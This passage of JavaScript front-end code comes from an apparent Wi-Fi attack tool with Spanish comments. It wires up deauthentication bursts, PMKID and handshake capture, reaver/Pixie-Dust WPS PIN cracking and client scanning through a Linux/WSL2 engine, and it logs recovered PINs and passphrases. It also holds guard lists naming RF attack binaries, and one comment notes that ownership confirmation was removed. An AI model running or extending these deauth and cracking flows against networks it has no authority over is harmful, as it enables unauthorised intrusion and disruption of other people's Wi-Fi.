  const c = document.getElementById('wsl-chan');
  return {
    bssid: (b && b.value || '').trim(),
    channel: c && parseInt(c.value) ? parseInt(c.value) : 11
  };
};
window.wslShow = async function (tag, p) {
  try {
    const r = await p;
    if (r.stdout) log(r.stdout, 'ok');
    if (r.stderr) log(r.stderr, r.success ? 'info' : 'warn');
    log(`[${tag} ${r.success ? 'OK' : 'ERROR'}] ${r.message}`, r.success ? 'ok' : 'error');
  } catch (err) { log(`[${tag}] FATAL: ${err}`, 'error'); }
};
// ── WSL streams en vivo (verbose real de WSL2 en el panel) ─────────────
// Igual que invokeAttack pero con los comandos wsl_*_stream que emiten
// attack-progress desde dentro de WSL2: la salida de hcxdumptool/airodump/
// aireplay se ve EN VIVO en el panel del tab Ataque.
async function invokeWslStream(cmd, args) {
  if (String(cmd || '').startsWith('wsl_') && /stream|deauth|pmkid|airodump/i.test(cmd)) {
    log('[blocked] Stream/receta WSL legacy retirada: Atacar/captura usan el motor Linux (linux_*).', 'warn');
    return false;
  }
  if (attackIsBusy()) { log(`⚠️ Ya hay un ataque en curso; deténlo antes.`, 'warn'); return false; }
  log(`>>> WSL2 (streaming): ${cmd} ${JSON.stringify(args)}`, 'info');
  setAttackRunning(true, 'WSL2: ' + cmd.replace('wsl_', '').replace('_stream', '') + ' en curso…');
  showProgress(true);
  currentAttackId = cmd; // el id real que registra el backend (cancel_attack lo encuentra)
  const t0 = performance.now();
  try {
    const r = await window.__invoke(cmd, args);
    const ms = Math.round(performance.now() - t0);
    // El verbose ya llegó en vivo vía attack-progress; aquí solo el cierre.
    if (r?.stderr) log(`[WSL2 stderr] ${r.stderr}`, 'warn');
    log(r?.success ? `✅ WSL2 terminó OK (${ms} ms)` : `⚠️ WSL2 finalizó (exit=${r?.exit_code ?? '?'}) en ${ms} ms`, r?.success ? 'ok' : 'warn');
    return !!r?.success;
  } catch (err) {
    log(`[FATAL ${cmd}] ${err}`, 'error');
    return false;
  } finally {
    currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
}

window.wslStreamPmkid = function () {
  log('[linux] PMKID/handshake: usa Atacar (Normal) o doWslPmkid — motor linux_capture_pcap.', 'info');
  return window.doWslPmkid();
};
window.wslStreamAirodump = function () {
  log('[linux] airodump: redirige a linux_clients_scan…', 'info');
  return window.doWslAirodump();
};
window.wslStreamDeauth = function () {
  return window.doWslDeauth();
};

window.doWslHealth = async function () {
  const line = document.getElementById('wsl-health-line');
  if (line) line.textContent = 'Estado WSL2: verificando (6-15s, incluye probe RX)…';
  log('>>> Salud del puente WSL2 (distro + wlan0 + monitor + RX 6s)…', 'info');
  try {
    const r = await window.__invoke('wsl_health', { iface: 'wlan0' });
    // El informe viene línea a línea en stdout: cada paso con su veredicto.
    if (r.stdout) r.stdout.split('\n').filter(Boolean).forEach(l => log(l, l.includes('OK') || l.includes('VIVA') ? 'ok' : 'warn'));
    log(`[${r.success ? 'OK' : 'FALLO'}] ${r.message}`, r.success ? 'ok' : 'warn');
    if (line) {
      line.textContent = 'Estado WSL2: ' + (r.success ? '✅ RF OPERATIVA — puedes atacar' : '❌ con fallos (ver consola)');
      line.style.color = r.success ? 'var(--green)' : 'var(--red)';
    }
  } catch (err) {
    log(`[wsl_health] FATAL: ${err}`, 'error');
    if (line) { line.textContent = 'Estado WSL2: error inesperado (' + err + ')'; line.style.color = 'var(--red)'; }
  }
};
window.doWslPmkid = async function () {
  const t = window.wslTarget();
  const bssid = t.bssid || (typeof getSelectedBssid === 'function' ? getSelectedBssid() : '');
  if (!bssid || !t.channel) { log('PMKID/captura Linux: indica BSSID y canal (panel WSL u objetivo).', 'warn'); return; }
  log(`>>> Linux: captura+deauth ${bssid} CH${t.channel} 60s…`, 'info');
  try {
    const r = await window.deauthBurst({ bssid, ssid: targetSsid(), channel: t.channel, seconds: 60, deauthCount: 10 });
    if (r && r.success) log(`[pmkid] OK: ${r.hashes} hash(es) → ${r.output_file}`, 'ok');
    else log('[pmkid] ' + (r && r.message ? r.message : 'sin material'), 'warn');
  } catch (e) { log('[pmkid] FATAL: ' + e, 'error'); }
};
window.doWslAirodump = async function () {
  const t = window.wslTarget();
  const ch = t.channel || (typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0;
  log(`>>> Linux: airodump-ng (clientes) CH${ch || 'todos'} 20s…`, 'info');
  try {
    const r = await window.__invoke('linux_clients_scan', { channel: ch, seconds: 20 });
    if (r && r.output) logToolOutput('airodump', r.output, 'info');
    log('[linux] ' + ((r && r.message) || ''), r && r.success ? 'ok' : 'warn');
  } catch (e) { log('[airodump-linux] FATAL: ' + e, 'error'); }
};
window.doWslWash = async function () {
  log('>>> Linux: wash (detección WPS) 20s…', 'info');
  try {
    const r = await window.__invoke('linux_wps_scan', { seconds: 20 });
    if (r && r.output) logToolOutput('wash', r.output, 'info');
    log('[linux] ' + ((r && r.message) || ''), r && r.success ? 'ok' : 'warn');
    if (r && r.entries && typeof renderWashRows === 'function') renderWashRows(r.entries);
  } catch (e) { log('[wash-linux] FATAL: ' + e, 'error'); }
};
window.doWslDeauth = async function () {
  const t = window.wslTarget();
  if (!t.bssid) { log('Deauth cancelada: escribe el BSSID de TU ap.', 'warn'); return; }
  log(`>>> Linux: deauth x10 a ${t.bssid} CH${t.channel}…`, 'info');
  await window.linuxAirplay({ mode: 'deauth', bssid: t.bssid, channel: t.channel, count: 10 });
};
window.doWslReaver = async function () {
  const t = window.wslTarget();
  if (!t.bssid) { log('Reaver cancelado: escribe el BSSID de TU ap.', 'warn'); return; }
  log(`>>> Linux: reaver 60s contra ${t.bssid} (AP propio)…`, 'info');
  try {
    const r = await window.__invoke('linux_reaver', { bssid: t.bssid, channel: t.channel, pin: null, pixie: false, seconds: linuxSeconds('reaverSeconds', 300) });
    if (r && r.output) logToolOutput('reaver', r.output, r.success ? 'ok' : 'info');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    renderWpsResult((r && r.output) || '');
  } catch (e) { log('[linux] reaver FATAL: ' + e, 'error'); }
};
window.doWslKill = async function () {
  log('>>> Linux: cancelar herramientas RF en curso (linux_cancel)…', 'info');
  try {
    const r = await window.__invoke('linux_cancel');
    log('[linux_cancel] ' + ((r && r.message) || (r && r.success ? 'OK' : 'sin respuesta')), r && r.success !== false ? 'ok' : 'warn');
  } catch (e) { log('[linux_cancel] FATAL: ' + e, 'error'); }
};

// ── Veredicto de hardware (RT3070: informativo, sin bloqueos) ─────────────
// Al abrir el tab Ataque mide (check_injection_capability) si el adaptador
// inyecta y lo muestra en #hw-cap-line. NADA se bloquea: los botones siguen
// lanzables y el pipeline pasivo sigue siendo el camino principal.
// (applyHardwareGates: definido en el IIFE Linux al final del archivo)

// ── TX por USB crudo (RT3070 + WinUSB) — hito 2026-09-22 ─────────────────
// Envuelve los binarios driver_re/usb_tx (probe/init/tx/diag) vía comandos
// usb_raw_*. Requiere la antena rebindeada a WinUSB (ver driver_re/usb_tx).

// Scan por USB crudo (2026-09-23): rt3070_scan salta canales 1-13, parsea
// beacons y devuelve redes. Se fusionan con lastNets (prioridad USB: es el
// scan que "ve" la antena cuando está en WinUSB) y se refresca la tabla de
// Escanear + el selector de objetivo — clicables igual que el scan netsh.
window.usbRawScan = async function () {
  log('[usb-raw] usbRawScan: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.usbRawShow = function (r) {
  log('[usb-raw] usbRawShow: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.usbRawStatus = async function () {
  log('[usb-raw] usbRawStatus: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.usbRawInit = async function () {
  log('[usb-raw] usbRawInit: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.usbRawTxBeacon = async function () {
  log('[usb-raw] usbRawTxBeacon: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.usbRawDiag = async function () {
  log('[usb-raw] usbRawDiag: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.aicPickClient = function (mac) {
  log('[legacy] aicPickClient: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};

// Frecuencia del panel AIC: campo manual > canal del objetivo (regla 8 del
// proyecto). Antes caía a 5180 fijo y atacaba 5 GHz un objetivo de 2,4 (B5).
function aicFreqFromInput() {
  const raw = parseInt((((($('aic-freq') || {}).value) || '')).trim(), 10);
  if (Number.isFinite(raw) && raw >= 2400 && raw <= 6000) return raw;
  const ch = (typeof selectedChannel === 'function') ? selectedChannel() : undefined;
  return (ch && window.channelToFreqMhz(ch)) || 0;
}

window.aicDetectClients = async function () {
  log('[legacy] aicDetectClients: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};
window.aicDeauth = async function () {
  log('[legacy] aicDeauth: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};
window.aicHandshake = async function () {
  log('[legacy] aicHandshake: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};
// E0-44: sonda WPS nativa (enrollee AIC, 1 intento). Exige confirmación
// explícita de red propia/autorizada; NO promete PSK (el worker llega a M3/M4,
// primera mitad del PIN). Si la asociación no completa, se reporta tal cual.
window.aicWpsProbe = async function () {
  log('[legacy] aicWpsProbe: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};
window.aicWpsRegistrar = async function () {
  log('[legacy] aicWpsRegistrar: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};
// E0-46 F4: bucle WPS PIN por mitades (P1 0000-9999 / P2 000-999). Reutiliza
// el enlace asociado y recorre M1-M8 por PIN; limites en config/uifipill.json
// (wps.pinDelayMs, wps.stepTimeoutMs, wps.maxAttempts). El PIN va enmascarado
// en los intentos; se muestra solo cuando el AP lo confirma (M4+M6), con o sin
// M8/PSK. La PSK es éxito real de M8; el PIN confirmado es objetivo parcial.
listen('wps-progress', (ev) => {
  const p = (ev && ev.payload) || {};
  const prog = $('aic-wps-progress');
  if (prog && p.message) prog.textContent = p.message;
  if (p.phase === 'attempt' && p.message) log('[wps] ' + p.message, 'info');
});

window.aicWpsPinLoop = async function () {
  log('[legacy] aicWpsPinLoop: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};

window.aicWpsCancel = async function () {
  log('[legacy] aicWpsCancel: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};

// ── Motor Linux (WSL2 «uifipill-wps»): WiFi USB real en Linux ─────────────
// Redes (iw), WPS (wash) y clientes (airodump) se ejecutan en la distro
// headless y se fusionan con la tabla principal y la columna WPS de la app.
function linuxOut(msg) {
  const el = $('linux-out');
  if (el) el.textContent = msg || '';
}
function linuxSetStatus(msg) {
  const el = $('linux-status');
  if (el) el.textContent = msg;
}
window.linuxSetAntenna = async function (id) {
  try {
    await window.__invoke('linux_set_antenna', { id });
    localStorage.setItem('uifipill-linux-antenna', id);
    return true;
  } catch (e) {
    linuxSetStatus('Error antena: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};

async function ensureLinuxAntenna() {
  const sel = $('linux-antenna');
  const id = (sel && sel.value) || localStorage.getItem('uifipill-linux-antenna') || 'a69c:8d83';
  if (sel && sel.value !== id) sel.value = id;
  return window.linuxSetAntenna(id);
}

window.aicSoftReset = async function () {
  log('[legacy] aicSoftReset: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};

window.linuxEngineStatus = async function () {
  linuxSetStatus('Comprobando motor Linux…');
  try {
    await ensureLinuxAntenna();
    const r = await window.__invoke('linux_engine_status');
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.ready) ? 'ok' : 'warn');
    return !!(r && r.ready);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};
window.linuxScanNetworks = async function () {
  linuxSetStatus('Escaneando redes con Linux (iw)…');
  try {
    await ensureLinuxAntenna();
    const r = await window.__invoke('linux_scan_networks');
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    const nets = (r && r.networks) || [];
    if (nets.length) {
      const by = new Map((lastNets || []).map(x => [String(x.bssid || '').toUpperCase(), x]));
      nets.forEach(n => {
        const k = String(n.bssid || '').toUpperCase();
        if (!k) return;
        const prev = by.get(k) || {};
        by.set(k, {
          ...prev,
          ssid: n.ssid || prev.ssid || '(oculta)',
          bssid: k,
          channel: n.channel || prev.channel,
          signal: (n.signal != null && n.signal !== 0) ? n.signal : prev.signal,
          security: n.security || prev.security || '',
          wps_known: n.wps_known || prev.wps_known || false,
          wps_version: n.wps_version || prev.wps_version || '',
          wps_locked: n.wps_locked || prev.wps_locked || false,
          wps_config_methods: (typeof n.wps_config_methods === 'number') ? n.wps_config_methods : (prev.wps_config_methods ?? null),
          wps_password_id: (typeof n.wps_password_id === 'number') ? n.wps_password_id : (prev.wps_password_id ?? null),
          wps_state: (typeof n.wps_state === 'number') ? n.wps_state : (prev.wps_state ?? null),
          wps_selected_registrar: n.wps_selected_registrar || prev.wps_selected_registrar || false,
          station_count: (typeof n.station_count === 'number') ? n.station_count : prev.station_count,
          source: 'linux',
        });
      });
      lastNets = [...by.values()].sort((a, b) => (b.signal || -999) - (a.signal || -999));
      syncTargetList();
      renderRowsKeepSelection(lastNets);
      log('[linux] ' + nets.length + ' red(es) fusionadas en la tabla principal.', 'ok');
    }
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};
window.linuxWpsScan = async function () {
  const secs = parseInt((($('linux-secs') || {}).value), 10) || 20;
  linuxSetStatus('Escuchando WPS con wash (' + secs + ' s)…');
  try {
    await ensureLinuxAntenna();
    const r = await window.__invoke('linux_wps_scan', { seconds: secs });
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    const wps = (r && r.wps) || [];
    if (wps.length) {
      mergeWpsEntries(wps.map(w => ({ ...w, ssid: w.essid })));
      renderRowsKeepSelection(lastNets);
      wps.slice(0, 15).forEach(w => log('[linux][wps] ' + (w.essid || w.bssid) + ' (' + w.bssid + ') · WPS ' + (w.wps_version || '?') + (w.wps_locked ? ' · LOCKED' : ' · abierta') + (w.vendor ? ' · ' + w.vendor : ''), w.wps_locked ? 'info' : 'ok'));
    }
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};
window.linuxClientsScan = async function () {
  const secs = parseInt((($('linux-secs') || {}).value), 10) || 20;
  const ch = (typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0;
  linuxSetStatus('Escuchando clientes con airodump (' + secs + ' s, canal ' + (ch || 'auto') + ')…');
  try {
    await ensureLinuxAntenna();
    const r = await window.__invoke('linux_clients_scan', { channel: ch, seconds: secs });
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    const cl = (r && r.clients) || [];
    if (cl.length) {
      // Fusiona los clientes de Linux en el mismo estado que usa la tabla
      // (_clientCounts por BSSID), como la medición pasiva de Windows.
      const byB = new Map();
      cl.forEach(c => {
        const k = String(c.bssid || '').toUpperCase();
        if (!k || k === '00:00:00:00:00:00' || k === '(NOT ASSOCIATED)') return;
        const arr = byB.get(k) || [];
        if (!arr.includes(c.mac)) arr.push(c.mac);
        byB.set(k, arr);
      });
      window._clientCounts = window._clientCounts || {};
      const stamp = Date.now();
      byB.forEach((macs, k) => { window._clientCounts[k] = { clients: macs, seconds: secs, route: 'linux', measuredAt: stamp }; });
      renderRowsKeepSelection(lastNets);
      refreshSabClients();
      log('[linux] ' + byB.size + ' red(es) con clientes fusionadas en la tabla.', 'ok');
    }
    cl.slice(0, 20).forEach(c => log('[linux] cliente ' + c.mac + ' en ' + (c.bssid || '?') + ' · ' + c.frames + ' tramas · ' + c.signal + ' dBm', 'info'));
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};

window.linuxReaverAttack = async function () {
  const bssid = (typeof getSelectedBssid === 'function' ? getSelectedBssid() : '') || (($('aic-bssid') || {}).value || '').trim();
  if (!bssid) { linuxSetStatus('Selecciona una red primero (Escanear).'); return false; }
  const ch = (typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0;
  const pin = (($('linux-reaver-pin') || {}).value || '').trim();
  const pixie = !!($('linux-reaver-pixie') || {}).checked;
  const secs = parseInt((($('linux-reaver-secs') || {}).value), 10) || 90;
  linuxSetStatus('reaver en curso (' + secs + ' s' + (pixie ? ', Pixie' : '') + ') contra ' + bssid + '…');
  log('[linux] reaver ' + bssid + ' canal ' + (ch || 'auto') + ' ' + secs + 's' + (pixie ? ' -K 1' : '') + (pin ? ' PIN ' + pin.replace(/\d/g, '*') : ''), 'warn');
  const stopBtn = $('aic-wps-stop');
  window._aicWpsLoopBusy = true;
  if (stopBtn) stopBtn.disabled = false;
  try {
    await ensureLinuxAntenna();
    const r = await window.__invoke('linux_reaver', { bssid, channel: ch, pin: pin || null, pixie, seconds: secs });
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    if (r && r.pin) log('[linux] PIN: ' + r.pin, 'ok');
    if (r && r.psk) log('[linux] PSK: ' + r.psk, 'ok');
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  } finally {
    window._aicWpsLoopBusy = false;
    if (stopBtn) stopBtn.disabled = true;
  }
};

window.aicMon = async function () {
  log('[legacy] aicMon: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};
window.usbRawDeauth = async function () {
  log('[usb-raw] usbRawDeauth: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

// ── Ataque deauth completo en un clic (ciclo con UNA antena) ─────────────
// Estrategia realista con una sola RT3070:
//   1) Chip en WinUSB → deauth al objetivo (el cliente se reconecta en 2-5 s)
//   2) Revertir a netr28ux (restore_netr28ux.ps1) — la antena vuelve a ser WiFi
//   3) La reconexión del cliente llega durante/tras el restore → captura Npcap
// El usuario debe lanzar la captura Npcap (paso B) justo después del deauth.
// NOTA: mientras el chip está en WinUSB, Npcap NO ve la antena. El deauth dura
// ~2 s y el restore ~5 s: la ventana de captura es la reconexión posterior.
window.usbRawAttackCycle = async function () {
  log('[usb-raw] usbRawAttackCycle: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

// ── Sniff + Handshake con UNA sola antena (RX por USB crudo) ─────────────
// El chip WinUSB ahora TAMBIÉN escucha (EP 0x81, port del path RX rt2x00usb).
// Igual que en Linux (WSL2): deauth y captura con el MISMO chip, sin rebinds.
window.usbRawSniff = async function (secs) {
  log('[usb-raw] usbRawSniff: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

// ── E0-11: ESCUCHA LARGA SOSTENIDA (≥5 min, cancelable, restore al cierre) ──
// Diferencia con usbRawSniff (corto, síncrono): corre en BACKGROUND vía
// usb_raw_sniff_bg → eventos attack-progress con PROGRESS cada 10 s (barra de
// frames/KB), cancelable con ■ Detener (cancel_attack mata el child) y
// watchdog secs+30 en el backend. Al cerrar restaura la antena a WiFi normal
// (checkbox) y lo VERIFICA con detect_adapters — sin éxito simulado (regla 2).
window.usbRawSniffLong = async function () {
  log('[usb-raw] usbRawSniffLong: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

// Restaura la antena a WiFi normal (rebind netr28ux, UAC) y VERIFICA el
// resultado con detect_adapters en polling (hasta 150 s). Devuelve true solo
// cuando la antena es visible de nuevo para el stack WiFi.
window.usbRawRestore = async function () {
  log('[usb-raw] usbRawRestore: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

// Flujo completo con UNA antena: deauth + captura del handshake del mismo chip.
window.usbRawHandshake = async function () {
  log('[usb-raw] usbRawHandshake: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows USB raw retirada; usa motor Linux.' };
};

window.doAicWpsScan = async function () {
  return window.doWpsScanAny();
};

window.doWpsScanAny = async function () {
  try {
    const wpsSecs = Math.max(20, parseInt((window._appConfig && window._appConfig.linux && window._appConfig.linux.wpsSeconds) || 30, 10) || 30);
    const r = await window.__invoke('linux_wps_scan', { seconds: wpsSecs });
    if (r && r.output) logToolOutput('wash', r.output, 'info');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    const list = (r && r.wps) || [];
    mergeWpsEntries(list);
    log(`WPS Linux: ${list.length} red(s) WPS`, list.length ? 'ok' : 'warn');
    flowResult(`WPS Linux: ${list.length} red(s) WPS detectada(s).`);
    return !!(r && r.success);
  } catch (e) {
    log('[WPS Linux] ERROR: ' + e, 'error');
    return false;
  }
};

// ── Registro central de objetivo antes de TX (sin avisos de propiedad) ────────
// Ninguna vía TX evita `ensureAttackTargetAuthorized` (cont.60: ya no pide
// confirmación de propiedad; solo registra/loguea y exige BSSID). Defensa en
// profundidad sobre `window.__invoke`: cubre TODAS las vías UI/IA/legacy.
// Offline cracking NO se incluye. Los conjuntos conservan el nombre D19_*.
const D19_TARGETED_TX_COMMANDS = new Set([
  // AIC
  'aic_handshake', 'aic_deauth',
  // Npcap / aireplay / WPS / PMKID / handshake
  'deauth_inject', 'disassoc_inject', 'fakeauth_inject', 'arp_replay_inject',
  'chopchop_inject', 'cafe_latte_attack', 'fragment_inject',
  'pmkid_capture', 'pmkid_capture_bg', 'capture_handshake_bg',
  'capture_until_eapol', 'convert_assoc_pmkid',
  'wps_pbc_attack_bg',
  // Rogue / flood (objetivo puede ser `*` si no hay BSSID real)
  'beacon_flood', 'rogue_ap',
  // USB raw TX / PMKID / probes
  'usb_raw_assoc', 'usb_raw_deauth', 'usb_raw_tx_beacon',
  // WSL Linux TX/captura con posible deauth/PMKID/reaver
  'wsl_deauth', 'wsl_pmkid_capture',
]);
const D19_UNTARGETED_TX_COMMANDS = new Set([
  'injection_test', // prueba de inyección sin objetivo BSSID; se registra un objetivo sintético
  'aic_mon_capture', // también `window.aicMon`; doble guardia de registro
]);
// `interactive_inject` no requiere BSSID, pero pasa por el registro de objetivo.
D19_UNTARGETED_TX_COMMANDS.add('interactive_inject');

function d19Arg(a, names, fallback = '') {
  for (const n of names) {
    if (a && a[n] != null && String(a[n]).trim() !== '') return a[n];
  }
  return fallback;
}
function d19CommandTarget(cmd, a = {}) {
  const bssid = String(d19Arg(a, [
    'bssid', 'targetBssid', 'target_bssid', 'apBssid', 'ap_bssid', 'BSSID',
    'bssidFilter', 'bssid_filter', 'essidBssid',
  ], '')).trim();
  const ssid = String(d19Arg(a, [
    'ssid', 'essid', 'targetSsid', 'target_ssid', 'SSID', 'ESSID', 'name',
  ], '')).trim();
  const channel = parseInt(d19Arg(a, [
    'channel', 'ch', 'channelFilter', 'channel_filter', 'channelNumber',
  ], 0), 10) || 0;
  const freq = parseInt(d19Arg(a, ['freq', 'freqMhz', 'frequency', 'freq_mhz'], 0), 10) || 0;
  return { bssid, ssid, channel, freq, source: cmd };
}
function d19TargetedBssid(cmd, a) {
  const t = d19CommandTarget(cmd, a);
  if (t.bssid) return t.bssid;
  if (cmd === 'beacon_flood' || cmd === 'rogue_ap' || cmd === 'usb_raw_tx_beacon') return '*';
  return ''; // fail-closed: objetivo BSSID obligatorio para TX dirigido
}
function d19TargetedSsid(cmd, a) {
  const t = d19CommandTarget(cmd, a);
  if (t.ssid) return t.ssid;
  if (cmd === 'beacon_flood' || cmd === 'usb_raw_tx_beacon') return a?.essid || a?.name || '(sin SSID/ESSID)';
  if (cmd === 'rogue_ap') return a?.essid || '(AP falso)';
  const bssid = d19TargetedBssid(cmd, a);
  if (bssid && typeof lastNets !== 'undefined' && Array.isArray(lastNets)) {
    const n = lastNets.find(x => String(x?.bssid || '').toUpperCase() === String(bssid).toUpperCase());
    if (n && n.ssid) return n.ssid;
  }
  return '';
}

const D19_WSL_EXEC_TX_BINARIES = new Set([
  'aireplay-ng', 'mdk3', 'mdk4', 'airbase-ng', 'reaver', 'reaver-wps', 'bully', 'hcxdumptool',
]);
function d19BaseName(p) { return String(p || '').split(/[\\/]/).pop().replace(/\.(exe|bin)$/i, ''); }
function d19WslExecParts(a = {}) {
  const command = String(a.command || a.cmd || '');
  const args = Array.isArray(a.args) ? a.args.map(String) : [];
  return { command, args, flat: [command, ...args].join(' ') };
}
function d19WslExecLooksTx(a = {}) {
  const p = d19WslExecParts(a);
  const base = d19BaseName(p.command);
  if (D19_WSL_EXEC_TX_BINARIES.has(base)) return true;
  if ((base === '/bin/sh' || base === 'sh' || base === 'bash' || base === '/bin/bash')) {
    for (const bin of D19_WSL_EXEC_TX_BINARIES) if (p.flat.includes(bin)) return true;
  }
  return false;
}
function d19WslExecTarget(a = {}) {
  const p = d19WslExecParts(a);
  const flat = p.flat;
  const reMac = '((?:[0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2})';
  // Extracción best-effort; si no hay MAC se registra un objetivo sintético `*`.
  const macMatches = flat.match(new RegExp(reMac, 'g')) || [];
  const bssid = macMatches[0] || '*';
  let ssid = '';
  const ssidMatch = flat.match(/(?:-e|--essid)\s+(?:"([^"]+)"|'([^']+)'|(\S+))/i);
  if (ssidMatch) ssid = ssidMatch[1] || ssidMatch[2] || ssidMatch[3] || '';
  return { bssid, ssid: ssid || d19BaseName(p.command), source: 'wsl_exec' };
}

async function d19ConfirmUntargeted(cmd, label = cmd) {
  const keyBssid = '__UNTARGETED__';
  const keySsid = String(label || cmd);
  return window.ensureAttackTargetAuthorized({
    bssid: keyBssid, ssid: keySsid, source: cmd,
  });
}

function installD19InvokeGuard() {
  const original = window.__invoke;
  if (!original || original.__d19AttackGuard) return;
  const WINDOWS_RF_COMMANDS = new Set([
    'scan_wifi', 'scan_airodump_bg', 'pmkid_capture_bg', 'capture_handshake_bg',
    'pmkid_capture', 'capture_handshake', 'native_capture',
    'activate_monitor', 'restore_managed', 'set_monitor_channel', 'monitor_status',
    'set_monitor_mode', 'set_managed_mode', 'detect_adapters', 'check_injection_capability',
    'wifi_reset_admin', 'aic_vendor_restore', 'aic_soft_reset', 'wash_scan',
    'wps_pbc_attack_bg', 'wps_pin_bruteforce', 'wps_pbc_attack', 'wps_pixiedust',
    'wps_bruteforce_reaver', 'wps_aic_binding_state',
    'deauth_inject', 'disassoc_inject', 'arp_replay_inject', 'beacon_flood',
    'chopchop_inject', 'rogue_ap', 'injection_test', 'fakeauth_inject',
    'cafe_latte_attack', 'fragment_inject', 'interactive_inject',
  ]);
  // Recetas WSL paralelas (wsl.rs): reaver/wash/aireplay van solo por linux_engine.
  const WSL_LEGACY_RF_COMMANDS = new Set([
    'wsl_deauth', 'wsl_deauth_stream', 'wsl_wash', 'wsl_pmkid_capture', 'wsl_airodump',
    'wsl_pmkid_stream', 'wsl_airodump_stream',
  ]);
  async function guardedInvoke(cmd, args = {}, ...rest) {
    const name = String(cmd || '');
    if (WINDOWS_RF_COMMANDS.has(name) || name.startsWith('usb_raw_') || name.startsWith('aic_')) {
      throw new Error('[blocked] Ruta Windows retirada: usa el motor Linux (linux_*).');
    }
    if (WSL_LEGACY_RF_COMMANDS.has(name)) {
      throw new Error('[blocked] Receta WSL legacy retirada: usa el motor Linux (linux_capture_pcap, linux_wps_scan, linux_reaver, linux_airplay).');
    }
    const a = args || {};
    if (D19_TARGETED_TX_COMMANDS.has(name)) {
      const t = d19CommandTarget(name, a);
      const authorized = await window.ensureAttackTargetAuthorized({
        ...t,
        bssid: d19TargetedBssid(name, a),
        ssid: d19TargetedSsid(name, a),
        source: name,
      });
      if (!authorized) throw new Error('[safety] Bloqueado: objetivo TX sin BSSID válido');
    } else if (D19_UNTARGETED_TX_COMMANDS.has(name)) {
      const label = name === 'interactive_inject' ? 'aireplay interactive'
        : name === 'aic_mon_capture' ? 'captura AIC monitor (todas las tramas/frecuencias)'
          : name;
      if (!(await d19ConfirmUntargeted(name, label))) throw new Error('[safety] Bloqueado: acción sin objetivo BSSID válido');
    } else if (name === 'wsl_exec' && d19WslExecLooksTx(a)) {
      throw new Error('[blocked] wsl_exec con herramientas RF (reaver/bully/aireplay/…) retirado: usa comandos linux_* del motor integrado.');
    }
    return await original.call(this, name, args, ...rest);
  }
  guardedInvoke.__d19AttackGuard = true;
